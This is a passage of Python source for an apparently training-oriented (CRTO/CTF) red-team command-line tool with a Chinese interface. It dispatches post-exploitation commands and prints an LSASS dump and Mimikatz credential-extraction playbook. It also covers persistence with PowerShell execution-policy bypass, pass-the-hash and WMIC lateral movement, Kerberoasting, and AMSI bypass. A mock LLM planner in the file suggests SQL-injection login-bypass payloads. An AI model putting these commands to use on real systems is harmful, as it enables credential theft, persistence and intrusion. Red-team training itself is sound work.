                    console.print(Panel(f"[bold cyan]從 {args.url} 提取到的資訊[/bold cyan]"))
                    for key, values in results.items():
                        if values:
                            table = Table(title=key.replace('_', ' ').title())
                            table.add_column("內容", style="green")
                            for value in values:
                                table.add_row(value.strip())
                            console.print(table)
                else:
                    console.print(f"[yellow]在 {args.url} 中未提取到任何敏感資訊。[/yellow]")

            elif args.web_cmd == "detect-shells":
                results = analyzer.detect_web_shells(base_url=args.url, **recon_profile)
                if results:
                    table = Table(title=f"發現的潛在 Web Shell - {args.url}")
                    table.add_column("URL", style="red")
                    table.add_column("檢測到的特徵", style="yellow")
                    for item in results:
                        table.add_row(item['url'], item['signature_found'])
                    console.print(table)

        except ImportError:
            print("[!] 錯誤: rich 模組未安裝。請執行 `pip install rich`。")
        except EnvironmentError as e:
            print(f"[!] 錯誤: {e}")
        except Exception as e:
            print(f"[!] 發生未知錯誤: {e}")

    def handle_osint(self, args: argparse.Namespace):
        """處理 OSINT 命令"""
        try:
            from rich.table import Table
            from rich.console import Console
            from rich.panel import Panel
            console = Console()
            analyzer = OSINTAnalyzer()

            if args.osint_cmd == "whois":
                results = analyzer.get_whois_info(domain=args.domain)
                if results:
                    table = Table(title=f"Whois 資訊 - {args.domain}", show_header=False)
                    table.add_column("欄位", style="cyan")
                    table.add_column("資訊", style="green")
                    for key, value in results.items():
                        # 將列表格式化為字串
                        display_value = ', '.join(value) if isinstance(value, list) else str(value)
                        if display_value: # 只顯示有值的欄位
                            table.add_row(key.replace('_', ' ').title(), display_value)
                    console.print(table)

            elif args.osint_cmd == "dns":
                results = analyzer.get_dns_records(domain=args.domain)
                if results:
                    console.print(Panel(f"[bold cyan]DNS 紀錄 - {args.domain}[/bold cyan]"))
                    for r_type, records in results.items():
                        if records:
                            table = Table(title=f"{r_type} 紀錄")
                            table.add_column("紀錄值", style="green")
                            for record in records:
                                table.add_row(record)
                            console.print(table)
            
            elif args.osint_cmd == "cert":
                results = analyzer.get_ssl_cert_info(domain=args.domain)
                if results:
                    panel_content = f"[bold]主體:[/bold] [green]{results.get('subject', {}).get('commonName', 'N/A')}[/green]\n"
                    panel_content += f"[bold]簽發者:[/bold] [yellow]{results.get('issuer', {}).get('commonName', 'N/A')}[/yellow]\n"
                    panel_content += f"[bold]有效期從:[/bold] {results.get('valid_from')}\n"
                    panel_content += f"[bold]有效期至:[/bold] {results.get('valid_until')}\n"
                    
                    console.print(Panel(panel_content, title=f"SSL/TLS 憑證資訊 - {args.domain}", expand=False))

                    san_list = results.get('subject_alt_name', [])
                    if san_list:
                        table = Table(title="Subject Alternative Names (SANs)")
                        table.add_column("備用名稱", style="cyan")
                        for name in san_list:
                            table.add_row(name)
                        console.print(table)

        except ImportError:
            print("[!] 錯誤: rich 模組未安裝。請執行 `pip install rich`。")
        except EnvironmentError as e:
            print(f"[!] 錯誤: {e}")
        except Exception as e:
            print(f"[!] 發生未知錯誤: {e}")

    def handle_listen(self, args: argparse.Namespace):
        """處理 listen 命令，啟動外部接聽器腳本"""
        listener_script_path = self.scripts_dir / "listener.py"
        if not listener_script_path.exists():
            print(f"[!] 錯誤: 接聽器腳本未找到於 {listener_script_path}")
            return

        cmd = [sys.executable, str(listener_script_path), "--lhost", args.lhost, "--lport", str(args.lport)]
        
        try:
            print(f"[+] 正在啟動接聽器: {' '.join(cmd)}")
            # 使用 subprocess.run，因為接聽器本身是互動式的
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print("\n[!] 接聽器被手動中斷。")
        except Exception as e:
            print(f"[!] 啟動接聽器時發生錯誤: {e}")

    def handle_payload(self, args: argparse.Namespace):
        """處理 Payload 生成命令"""
        try:
            from rich.panel import Panel
            from rich.syntax import Syntax
            from rich.console import Console
            console = Console()
            generator = PayloadGenerator()

            if args.payload_cmd == "gen-revshell":
                result = generator.generate_reverse_shell(lhost=args.lhost, lport=args.lport, shell_type=args.type)
                console.print(Panel(f"[bold green]單行執行命令:[/bold green]\n{result['command']}", title="Reverse Shell Command", expand=False))
                
                # 對於 PowerShell，原始碼較長，單獨顯示
                if args.type == 'powershell':
                    syntax = Syntax(result['payload'], "powershell", theme="default", line_numbers=True)
                    console.print(Panel(syntax, title="PowerShell (原始碼)"))

            elif args.payload_cmd == "gen-webshell":
                result = generator.generate_web_shell(shell_type=args.type)
                syntax = Syntax(result['shell_code'], result['type'], theme="default", line_numbers=True)
                console.print(Panel(syntax, title=f"Web Shell ({result['filename']})"))

        except (ImportError, ValueError) as e:
            print(f"[!] 錯誤: {e}")
        except Exception as e:
            print(f"[!] 發生未知錯誤: {e}")

    def handle_exploit(self, args: argparse.Namespace):
        """處理 exploit 命令"""
        try:
            from rich.table import Table
            from rich.console import Console
            console = Console()
            manager = PoCManager()

            if args.exploit_cmd == "register":
                manager.register_poc(name=args.name, script_path=args.path, description=args.desc)

            elif args.exploit_cmd == "list":
                pocs = manager.list_pocs()
                if not pocs:
                    console.print("[yellow]尚未註冊任何 PoC。[/yellow]")
                    return
                
                table = Table(title="已註冊的 PoC 腳本")
                table.add_column("名稱", style="cyan", no_wrap=True)
                table.add_column("腳本路徑", style="green")
                table.add_column("描述", style="magenta")
                table.add_column("註冊時間", style="yellow")

                for name, details in pocs.items():
                    table.add_row(
                        name,
                        details.get('path', 'N/A'),
                        details.get('description', ''),
                        details.get('registered_at', 'N/A')
                    )
                console.print(table)

            elif args.exploit_cmd == "run":
                poc_path = manager.get_poc_path(name=args.name)
                if not poc_path:
                    return # 錯誤訊息已在 get_poc_path 中印出

                cmd = [sys.executable, poc_path] + args.poc_args
                
                try:
                    console.print(f"\n[bold green]🚀 正在執行 PoC '{args.name}'...[/bold green]")
                    console.print(f"   [dim]命令: {' '.join(cmd)}[/dim]\n")
                    # 使用 subprocess.run 來執行腳本並等待其完成
                    subprocess.run(cmd, check=True)
                except FileNotFoundError:
                    console.print(f"[bold red]❌ 錯誤: 找不到 Python 解釋器 '{sys.executable}' 或腳本 '{poc_path}'。[/bold red]")
                except subprocess.CalledProcessError as e:
                    console.print(f"[bold red]❌ PoC 腳本 '{args.name}' 執行失敗 (返回碼: {e.returncode})。[/bold red]")
                except KeyboardInterrupt:
                    console.print(f"\n[yellow]⚠️ PoC 執行被手動中斷。[/yellow]")

        except Exception as e:
            print(f"[!] 處理 exploit 命令時發生未知錯誤: {e}")

    def handle_persist(self, args: argparse.Namespace):
        """處理持久化指令。"""
        manager = PersistenceManager()
        command = ""

        if args.persist_cmd == "add-regkey":
            # 為了讓指令能在目標上正確執行，最好的執行方式是透過 powershell.exe
            command_to_run = f"powershell.exe -ExecutionPolicy Bypass -File {args.payload_path}"
            command = manager.add_registry_run_key(args.key_name, command_to_run)
        elif args.persist_cmd == "add-service":
            command = manager.get_create_service_cmd(args.service_name, args.display_name, args.bin_path)

        if command:
            panel = Panel(
                f"[code]{command}[/code]",
                title="[bold cyan]🚀 持久化指令生成成功[/bold cyan]",
                expand=False,
                border_style="cyan"
            )
            print(panel)
            print("\n[bold yellow]下一步:[/bold yellow]")
            print("1. 將 payload (`stealth_implant.ps1`) [bold]上傳[/bold]到目標的指定路徑。")
            print(f"   例如: `upload stealth_implant.ps1 {args.payload_path}`")
            print("2. 在 C2 session 中，執行以下生成的 PowerShell 指令以建立持久化:")
            print(f"    {command}")

    def handle_privesc(self, args: argparse.Namespace):
        """處理權限提升指令。"""
        checker = PrivilegeEscalationChecker()
        command = ""
        panel_title = "[bold cyan]🩺 權限提升檢查指令 🩺[/bold cyan]"
        next_step_title = "下一步"
        next_step_desc = "在您的 C2 會話中執行以上指令以檢查潛在的漏洞。"

        if args.privesc_cmd == "check-unquoted-paths":
            command = checker.get_unquoted_service_paths_cmd()

        elif args.privesc_cmd == "search-files":
            command = checker.get_sensitive_files_search_cmd(drive=args.drive)
            next_step_desc = f"在 C2 session 中，執行以下 PowerShell 指令來搜尋 {args.drive} 中的敏感檔案:"

        elif args.privesc_cmd == "check-always-installed":
            command = checker.get_always_install_elevated_cmd()
            next_step_desc = "在 C2 session 中，逐一執行以下指令來檢查 'AlwaysInstallElevated' 登錄檔項:"

        elif args.privesc_cmd == "check-writable-services":
            command = checker.get_writable_services_check_cmd()
            next_step_desc = "在 C2 session 中，執行以下 PowerShell 指令來檢查可寫的服務:"

        elif args.privesc_cmd == "search-reg-backups":
            command = checker.get_sam_system_backup_search_cmd()
            next_step_desc = "在 C2 session 中，執行以下指令來搜尋 SAM/SYSTEM 備份:"

        elif args.privesc_cmd == "list-stored-creds":
            command = checker.get_stored_credentials_cmd()
            next_step_desc = "在 C2 session 中，執行以下指令來列出儲存的憑證:"
        
        if command:
            panel = Panel(
                f"[code]{command}[/code]",
                title=panel_title,
                expand=False,
                border_style="cyan"
            )
            print(panel)
            print(f"\n[bold yellow]{next_step_title}:[/bold yellow]")
            print(f"[dim]{next_step_desc}[/dim]")


    def handle_creds(self, args: argparse.Namespace):
        """處理憑證相關指令。"""
        dumper = CredentialDumper()
        if args.creds_cmd == "dump-lsass":
            output_path = args.output
            dump_cmd = dumper.get_lsass_dump_cmd(output_path)
            
            instructions = f"""
[bold]🔥 LSASS 傾印與憑證提取作戰手冊 🔥[/bold]

[bold]第一步：在 C2 會話中執行傾印 (需要管理員權限)[/bold]
在一個已提權至 [red]SYSTEM[/red] 或 [red]Administrator[/red] 的 C2 會話中執行以下指令：
[code]{dump_cmd}[/code]

[bold]第二步：從目標下載 Dump 檔案[/bold]
執行成功後，使用 C2 的 'download' 功能將 dump 檔案取回：
[code]download {output_path} lsass.dmp[/code]

[bold]第三步：在本機使用 Mimikatz 提取憑證[/bold]
下載完成後，在您的攻擊機上開啟 Mimikatz，然後執行：
1. 開啟日誌記錄: [code]log lsass_credentials.txt[/code]
2. 讀取 Dump 檔案: [code]sekurlsa::minidump lsass.dmp[/code]
3. 提取憑證: [code]sekurlsa::logonPasswords[/code]

[dim]所有找到的憑證 (NTLM hashes, Kerberos tickets, 明文密碼) 將被儲存在 'lsass_credentials.txt' 中。[/dim]
"""
            panel = Panel(
                instructions,
                title="[bold red]🚨 憑證傾印攻擊鏈 🚨[/bold red]",
                expand=False,
                border_style="red"
            )
            print(panel)


    def handle_lateral(self, args: argparse.Namespace):
        """處理橫向移動指令。"""
        mover = LateralMovement()
        panel_title = ""
        panel_content = ""

        if args.lateral_command == "wmic-exec":
            wmic_cmd = mover.get_wmic_remote_exec_cmd(
                target_ip=args.target_ip,
                username=args.username,
                password=args.password,
                command_to_execute=args.command
            )
            panel_title = "[bold green]🚀 WMIC 遠端執行指令 🚀[/bold green]"
            panel_content = f"[code]{wmic_cmd}[/code]"

        elif args.lateral_command == "pth-wmi":
            pth_cmd = mover.get_pth_wmi_exec_cmd(
                target_ip=args.target_ip,
                username=args.username,
                ntlm_hash=args.ntlm_hash,
                domain=args.domain
            )
            panel_title = "[bold blue]🔑 Pass-the-Hash (WMI) 指令 🔑[/bold blue]"
            panel_content = f"[code]{pth_cmd}[/code]"

        if panel_content:
            panel = Panel(
                panel_content,
                title=panel_title,
                expand=False,
                border_style="cyan"
            )
            print(panel)


    def handle_loot(self, args: argparse.Namespace):
        """處理戰利品管理指令。"""
        loot_manager = LootManager()
        if args.loot_command == "add-cred":
            loot_manager.add_item(
                item_type="credential",
                value=args.password,
                source_host=args.host,
                user=args.username,
                notes=args.notes
            )
        elif args.loot_command == "add-hash":
            loot_manager.add_item(
                item_type="hash",
                value=args.ntlm_hash,
                source_host=args.host,
                user=args.username,
                notes=args.notes
            )
        elif args.loot_command == "add-note":
            loot_manager.add_item(
                item_type="note",
                value=args.note,
                source_host=args.host,
                notes=args.notes
            )
        elif args.loot_command == "show":
            loot_manager.list_loot()


    def handle_kerberos(self, args: argparse.Namespace):
        """處理 Kerberos 相關攻擊指令。"""
        attacker = KerberosAttacker()
        if args.kerberos_command == "roast":
            # 根據提供的參數確定驗證方法
            if args.password:
                auth_method = 'password'
                auth_value = args.password
            elif args.ntlm_hash:
                auth_method = 'hash'
                auth_value = args.ntlm_hash
            else:
                print("[bold red]錯誤:[/bold red] 您必須提供 '--password' 或 '--ntlm-hash' 其中之一進行驗證。")
                return

            roast_cmd = attacker.get_kerberoasting_cmd(
                dc_ip=args.dc_ip,
                domain=args.domain,
                username=args.username,
                auth_method=auth_method,
                auth_value=auth_value,
                output_file=args.output_file
            )
            
            print("\n[bold yellow]下一步:[/bold yellow]")
            print("在 C2 session 中，執行以下指令來執行 Kerberoasting:")
            print(Panel(roast_cmd, title="[bold cyan]在目標 C2 Session 中執行此指令[/bold cyan]", border_style="cyan", expand=False))
            print("\n[dim]此指令會花費一些時間。它會嘗試從目標網域控制器獲取服務帳戶的 TGS 票證。[/dim]")


    def handle_recon(self, args: argparse.Namespace):
        """處理內部偵察指令。"""
        recon = InternalRecon()
        command_info = {}

        if args.recon_command == "list-users":
            command_info = recon.get_domain_users_cmd()
        elif args.recon_command == "list-admins":
            command_info = recon.get_domain_admins_cmd()
        elif args.recon_command == "list-computers":
            command_info = recon.get_domain_computers_cmd()
        elif args.recon_command == "check-local-admins":
            command_info = recon.get_local_admins_cmd()
        elif args.recon_command == "find-shares":
            command_info = recon.get_network_shares_cmd(args.host)
        
        if command_info:
            panel = Panel(
                f"[code]{command_info['command']}[/code]",
                title=f"[bold cyan]🔎 {command_info['title']} 🔎[/bold cyan]",
                expand=False,
                border_style="cyan"
            )
            print(panel)
            print("[yellow]提示:[/yellow] [dim]在您的 C2 會話中執行以上指令以收集情報。[/dim]")

    def handle_evasion(self, args: argparse.Namespace):
        """處理防禦繞過指令。"""
        evasion = Evasion()
        if args.evasion_cmd == "gen-amsi-bypass":
            bypass_code = evasion.get_amsi_bypass_powershell()
            panel = Panel(
                f"[code]{bypass_code}[/code]",
                title="[bold purple]🛡️ PowerShell AMSI Bypass 🛡️[/bold purple]",
                expand=False,
                border_style="purple"
            )
            console = Console()
            console.print(panel)
            console.print("\n[yellow]提示:[/yellow] [dim]在執行您主要的 PowerShell payload 之前，先在目標上執行此指令。[/dim]")


    def _get_llm_prompt_and_schema(self, task_type: str) -> tuple[Optional[Path], Optional[Path]]:
        """根據任務類型獲取提示和Schema路徑"""
        mapping = {
            "web": ("ENUM.md", "enum.schema.json"),
            "pwn": ("REVERSE.md", "runbook_json.schema.json"),
            "reverse": ("REVERSE.md", "runbook_json.schema.json"),
            "api": ("ENUM.md", "enum.schema.json"),
            "kerberos": ("BH_PATHS.md", "bh_paths.schema.json"),
            "ctf": ("ENUM.md", "enum.schema.json"),
            "crto": ("BH_PATHS.md", "bh_paths.schema.json"),
            "prioritize": ("PRIORITIZE.md", "findings.schema.json"),
            "report": ("REPORT.md", None),
            "opsec": ("OPSEC.md", "opsec.schema.json"),
            "bh_paths": ("BH_PATHS.md", "bh_paths.schema.json"),
            "enum": ("ENUM.md", "enum.schema.json"),
            "runbook": ("RUNBOOK.md", "runbook_json.schema.json"),
            "blue_nids": ("BLUE_NIDS.md", "blue_nids.schema.json"),
        }
        prompt_file, schema_file = mapping.get(task_type, (None, None))
        prompt_path = self.prompts_dir / prompt_file if prompt_file else None
        schema_path = self.schemas_dir / schema_file if schema_file else None
        return prompt_path, schema_path

    def handle_show(self, args: argparse.Namespace):
        prompt_path, _ = self._get_llm_prompt_and_schema(args.task)
        if prompt_path and prompt_path.exists():
            print(prompt_path.read_text(encoding="utf-8"))
        else:
            print(f"[!] 未找到任務 '{args.task}' 的提示模板。")

    def handle_schema(self, args: argparse.Namespace):
        _, schema_path = self._get_llm_prompt_and_schema(args.task)
        if schema_path and schema_path.exists():
            print(str(schema_path))
        else:
            print(f"[!] 未找到任務 '{args.task}' 的 Schema。")

    def handle_export(self, args: argparse.Namespace):
        prompt_path, schema_path = self._get_llm_prompt_and_schema(args.task)
        if not prompt_path or not prompt_path.exists():
            print(f"[!] 未找到任務 '{args.task}' 的提示模板。")
            return
        
        content = prompt_path.read_text(encoding="utf-8")
        name = args.filename or f"{args.task.upper()}_PROMPT_{int(time.time())}.md"
        out_path = self.artifacts_dir / name
        out_path.write_text(content, encoding="utf-8")
        print(f"[ok] 已輸出提示至: {out_path}")
        if schema_path and schema_path.exists():
            print(f"     相關 Schema: {schema_path}")

    def _run_script(self, cmd: List[str]):
        """執行外部腳本的通用函式"""
        import subprocess
        try:
            subprocess.run(cmd, check=True, encoding="utf-8")
        except FileNotFoundError:
            print(f"[!] 錯誤：找不到腳本 {cmd[1]}")
        except subprocess.CalledProcessError as e:
            print(f"[!] 腳本執行失敗，返回碼 {e.returncode}")

    def _run_template_generation(self, args: argparse.Namespace):
        """根據參數執行對應的模板生成腳本"""
        kind = args.kind
        script_map = {
            "web": "ctf_web_template.py", "pwn": "ctf_pwn_template.py",
            "reverse": "reverse_analysis_template.py", "api": "web_api_enum_template.py",
            "kerberos": "crto_kerberos_template.py", "ctf": "ctf_quickstart.py",
            "crto": "crto_quickstart.py",
        }
        script_name = script_map.get(kind)
        if not script_name:
            print(f"[!] 不支援的模板類型: {kind}")
            return

        script_path = self.scripts_dir / script_name
        cmd = [sys.executable, str(script_path), "--outdir", args.outdir]

        if kind == "web":
            cmd.extend(["--target", args.target or "TARGET", 
                        "--cms", args.cms or "Generic", 
                        "--server", args.server or "Apache", 
                        "--lang", args.lang or "PHP"])
        elif kind == "ctf":
             cmd.extend(["--target", args.target or "TARGET", 
                        "--cms", args.cms or "", 
                        "--server", args.server or "", 
                        "--lang", args.lang or ""])
        elif kind in ["pwn", "reverse"]:
            cmd.extend(["--binary", args.target or "challenge"])
        elif kind == "api":
            cmd.extend(["--base", args.target or "http://TARGET"])
        elif kind in ["kerberos", "crto"]:
            cmd.extend(["--domain", args.domain or "corp.local"])
        
        self._run_script(cmd)

    def handle_template(self, args: argparse.Namespace):
        self._run_template_generation(args)

    def handle_exec(self, args: argparse.Namespace):
        script_path = self.scripts_dir / "executor.py"
        cmd = [sys.executable, str(script_path)]
        if args.cmd: cmd.extend(["--cmd", args.cmd])
        if args.cmd_file: cmd.extend(["--cmd-file", args.cmd_file])
        if args.allow: cmd.extend(["--allow", args.allow])
        if args.rps is not None: cmd.extend(["--rps", str(args.rps)])
        if args.jitter is not None: cmd.extend(["--jitter", str(args.jitter)])
        if args.profile: cmd.extend(["--profile", args.profile])
        if args.dry_run: cmd.append("--dry-run")
        if args.confirm: cmd.append("--confirm")
        self._run_script(cmd)

    def handle_plan(self, args: argparse.Namespace):
        plan_type = args.kind
        target_name = (args.target or args.domain or "target").replace("http://", "").replace("https://", "").replace("/", "_")
        timestamp = int(time.time())
        plan_output_dir = self.artifacts_dir / f"plan_{plan_type}_{target_name}_{timestamp}"
        plan_output_dir.mkdir(parents=True, exist_ok=True)
        print(f"[+] 開始生成 {plan_type} 攻擊計劃於 {plan_output_dir}")

        # 1. 輸出模板
        template_args = argparse.Namespace(**vars(args))
        template_args.outdir = str(plan_output_dir)
        self._run_template_generation(template_args)

        # 2. 顯示相關 Schema 路徑
        prompt_path, schema_path = self._get_llm_prompt_and_schema(plan_type)
        if schema_path and schema_path.exists():
            print(f"[ok] 相關 JSON Schema: {schema_path}")

        # 3. 載入並顯示 Profile
        profile_path = self.profiles_dir / f"{args.profile}.json"
        if profile_path.exists():
            print(f"[ok] 已載入 Profile: {profile_path}")
        else:
            print(f"[!] 未找到 Profile: {profile_path}")

        if args.with_llm:
            print("[+] 啟用 LLM 輔助模式...")
            if not prompt_path or not prompt_path.exists():
                print(f"[!] 未找到 {plan_type} 的 LLM 提示模板。")
                return

            print(f"[ok] 使用提示模板: {prompt_path}")
            
            # 模擬 LLM 輸出
            llm_output = self._generate_mock_llm_output(args, plan_type)
            output_json_path = plan_output_dir / "llm_generated_plan.json"
            output_json_path.write_text(json.dumps(llm_output, ensure_ascii=False, indent=2), encoding="utf-8")
            print(f"[ok] 模擬 LLM 輸出已寫入：{output_json_path}")
            
            # 驗證 LLM 輸出
            if schema_path and schema_path.exists():
                schema_content = json.loads(schema_path.read_text(encoding="utf-8"))
                errors = json_validate.validate(schema_content, llm_output)
                if not errors:
                    print(f"[ok] LLM 輸出成功通過 Schema 驗證。")
                else:
                    print(f"[!] LLM 輸出未通過 Schema 驗證:")
                    for error in errors:
                        print(f"    - {error}")
            
            # 將 LLM 輸出作為證據寫入
            llm_output_bytes = output_json_path.read_bytes()
            evidence_writer.save_bytes(
                outdir=plan_output_dir,
                name="llm_generated_plan.json",
                data=llm_output_bytes,
                meta={"plan_type": plan_type, "target": args.target, "llm_model": "mock_llm"}
            )
            print(f"[ok] LLM 生成計劃已作為證據寫入索引。")

        print(f"[ok] {plan_type} 攻擊計劃生成完成。")

    def _generate_mock_llm_output(self, args, plan_type: str) -> dict:
        """根據 plan_type 和輸入參數生成模擬的 LLM 輸出，包含合規的 Exploit/Payload 概念建議。"""
        mock_output = {
            "plan_type": plan_type, "target": args.target, "timestamp": int(time.time()),
            "priority_findings": [], "opsec_score": 0.8,
            "opsec_guidelines": "避免高頻掃描，使用代理。",
            "runbook_steps": [], "exploit_suggestions": [], "payload_suggestions": [],
        }
        if plan_type == "web":
            # Add fields to satisfy enum.schema.json
            mock_output["dictionaries"] = ["/usr/share/wordlists/dirb/common.txt"]
            mock_output["enum_commands"] = [f"ffuf -w dictionaries[0] -u {args.target}/FUZZ"]
            
            mock_output["priority_findings"] = [{"item": f"Web 服務器 {args.server} 存在過時風險", "priority": "High", "reason": "舊版本已知漏洞多"}]
            mock_output["runbook_steps"] = ["使用 WhatWeb/Wappalyzer 確認指紋", f"針對 {args.cms} 進行漏洞掃描", "目錄枚舉"]
            if args.vuln_type == "SQLi":
                mock_output["exploit_suggestions"].append({
                    "concept": "SQL 注入繞過登入",
                    "details": "嘗試使用 ' OR 1=1-- - 類型 Payload 繞過登入驗證。",
                    "tools": ["SQLMap", "手動測試"],
                    "poc_logic_hint": "在 `exploit_scaffold.py` 中，使用 `requests.post` 發送 `username` 為 `' OR 1=1-- -` 的表單。",
                    "potential_payloads": ["' OR 1=1-- -", "' OR 'a'='a'"]
                })
        elif plan_type == "pwn":
            # Add fields to satisfy runbook_json.schema.json
            mock_output["steps"] = [
                {
                    "goal": "Check binary security mitigations",
                    "command": "checksec --file=./test_bin",
                    "evidence_ref": "checksec_output.txt",
                    "mitre_id": "T1068"
                },
                {
                    "goal": "Analyze binary logic",
                    "command": "ghidra ./test_bin",
                    "evidence_ref": "ghidra_analysis.md",
                    "mitre_id": "T1120"
                }
            ]
            mock_output["priority_findings"] = [{"item": f"二進位檔 {args.target} 存在棧溢出風險", "priority": "High", "reason": "缺乏 Canary 保護"}]
            mock_output["runbook_steps"] = ["用 checksec 檢查保護機制", "Ghidra/IDA Pro 逆向分析", "GDB 動態調試確定偏移量"]
            if args.vuln_type == "Stack Buffer Overflow":
                 mock_output["exploit_suggestions"].append({
                    "concept": "棧緩衝區溢出",
                    "details": "利用程序輸入長度超過緩衝區大小導致的溢出，覆寫返回地址以控制程序流程。",
                    "tools": ["GDB", "pwntools", "checksec"],
                    "poc_logic_hint": "在 `exploit_scaffold.py` 中，使用 `subprocess` 發送 `b'A'*OFFSET + p64(RET_ADDR)`。",
                })
        return mock_output


def main():
    assistant = CRTOAIAssistant()
    assistant.run()

if __name__ == "__main__":
    main()



